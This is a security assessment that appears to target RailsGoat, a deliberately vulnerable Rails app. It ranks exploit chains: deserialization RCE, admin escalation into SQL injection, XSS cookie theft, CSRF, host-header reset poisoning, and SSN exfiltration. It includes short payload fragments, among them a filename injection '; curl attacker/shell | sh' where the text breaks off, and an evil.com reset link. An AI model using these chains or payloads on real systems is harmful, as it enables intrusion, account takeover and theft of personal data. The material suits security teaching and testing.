# Exploit Chains — railsgoat

## Chain 1: Unauthenticated RCE via password-reset deserialization
**Vulns: 37 → 16 → 15 (+44 as root cause)** — *Rank 1*

1. **[37] Account enumeration** — confirm valid victim emails from authentication error messages.
2. **[16] Predictable, non-expiring reset token** — the reset token is derivable (MD5 of user email + hardcoded salt) and never expires, so the attacker can produce/forge a valid reset flow entry point for *any* user at any time.
3. **[15] `Marshal.load` on user-controlled input** — the reset-token parameter is fed to `Marshal.load`, giving attacker-controlled deserialization.
4. **Mechanism:** craft a Marshal payload using a gadget chain available in the app's bundle (e.g., ERB/Rack-style gadgets) and submit it as the reset token. `Marshal.load` instantiates the gadget chain → arbitrary code execution inside the Rails process.
5. **[44]** is the root cause enabling step 2 (hardcoded salt in `config/initializers/constants.rb` makes the token computable offline).

**Impact:** Unauthenticated Remote Code Execution.
**Precondition:** Knowledge of a valid email (supplied by 37); a usable deserialization gadget in the Gemfile.lock.

---

## Chain 2: Zero-click privilege escalation → full database compromise → all accounts taken over
**Vulns: 29 (or 28+30) → 4 → 36** — *Rank 2*

1. **[29] Mass assignment on registration (`permit!`)** — self-register with `admin=true` and land directly in the admin role. (Alternative path: [28] IDOR update on any account + [30] admin flag in permitted params to promote an existing account.)
2. **[4] SQL injection in admin analytics** — as admin, inject via attacker-controlled column names to dump arbitrary tables.
3. **[36] Unsalted MD5 password hashes** — exfiltrate the `users` table; MD5 without salt cracks at billions of guesses/sec on commodity GPUs.
4. **Mechanism:** registration request with `user[admin]=1` → admin dashboard → SQLi in the analytics column parameter (`?col=(select...)`) → dump password hashes → offline crack → log in as every user, including other admins.

**Impact:** Full account takeover of the entire user base + bulk data exfiltration.
**Precondition:** None beyond network access to registration (self-service escalation).

---

## Chain 3: Stored XSS → session theft → admin compromise
**Vulns: 42 → 46 → (28/30 or Chain 2 step 2)** — *Rank 3*

1. **[42] Stored XSS via `html_safe` on first name** — the first name renders in the shared header, executing in *every* authenticated user's browser, including admins.
2. **[46] Session cookie without HttpOnly** — injected JS reads `document.cookie` and exfiltrates the live session cookie.
3. **Mechanism:** register (or update profile, via [28]) with a JS payload as first name → admin browses the app → payload steals their session cookie → attacker replays the cookie → full admin session.
4. From admin session, pivot into [4] SQLi / [5] data exposure / [2] authz bypass.

**Impact:** Admin account takeover, then full DB compromise (merges into Chain 2 from step 2).
**Precondition:** Victim admin must view any page containing the header (near-certain).

---

## Chain 4: CSRF → password change → account takeover
**Vulns: 9 → 31 (or 9 → 28)** — *Rank 4*

1. **[9] `protect_from_forgery` commented out** — no CSRF token required on any state-changing request.
2. **[31] Password change without current-password verification** — a forged cross-site POST to the password-change endpoint sets a new password on the victim's account with no re-authentication.
3. **Variant:** same CSRF primitive against [28] IDOR update to change an *admin's* attributes (including admin flag on an attacker-controlled account) from the admin's own browser.

**Impact:** Account takeover (any user, including admins) driven purely by victim browsing a attacker-controlled page.
**Precondition:** Victim must be logged in and visit attacker content while authenticated.

---

## Chain 5: Host-header poisoning of reset emails → token capture → takeover
**Vulns: 11 → 16** — *Rank 5*

1. **[11] Mailer URL host from `Host` header** — request the reset page with `Host: evil.com`; the reset email is generated with links pointing at the attacker's domain.
2. **[16] Non-expiring token** — the captured token remains valid indefinitely, so even delayed capture works.
3. **Mechanism:** trigger password reset with spoofed Host → victim receives email with `https://evil.com/password_resets/<token>` → victim clicks (or attacker relies on link preview scanners) → token lands on attacker server → attacker resets the victim's password at their leisure.

**Impact:** Account takeover of any user whose reset email can be poisoned.
**Precondition:** Victim must click the poisoned link; app must not pin the mailer host.

---

## Chain 6: Mass SSN/PII exfiltration via IDOR + broken crypto
**Vulns: 32 → 39/45 → 40 (or 20)** — *Rank 6*

1. **[32] IDOR on `user_id` in work_info** — iterate `user_id` to retrieve every user's (encrypted) SSN and work info.
2. **[39]/[45] Hardcoded AES key and salt/IV in source** — decrypt all harvested SSNs offline; the key is public to anyone with repo access or via [12] arbitrary file read (`config/initializers/key.rb`).
3. **[40] AES-CBC without MAC** — even without the key, the malleable ciphertext enables a padding-oracle attack to decrypt record-by-record.
4. **Shortcut path:** [20] decryption oracle in `pay_controller` returns decrypted sensitive data to *any* caller directly — no crypto work needed.
5. **[41]** compounds impact: if data was written with the callback disabled, SSNs are plaintext the moment DB read access is obtained (e.g., via [4]/[27] SQLi).

**Impact:** Complete SSN/PII breach of all users.
**Precondition:** Any authenticated low-privilege account (for 32/20); file read or repo access for the key path.

---

## Chain 7: Authenticated RCE via upload → root container compromise
**Vulns: 33 → 1 (variants: 34, 14)** — *Rank 7*

1. **[33] OS command injection in `benefits.rb`** — upload a benefit form whose filename embeds shell metacharacters (`; curl attacker/shell | sh #`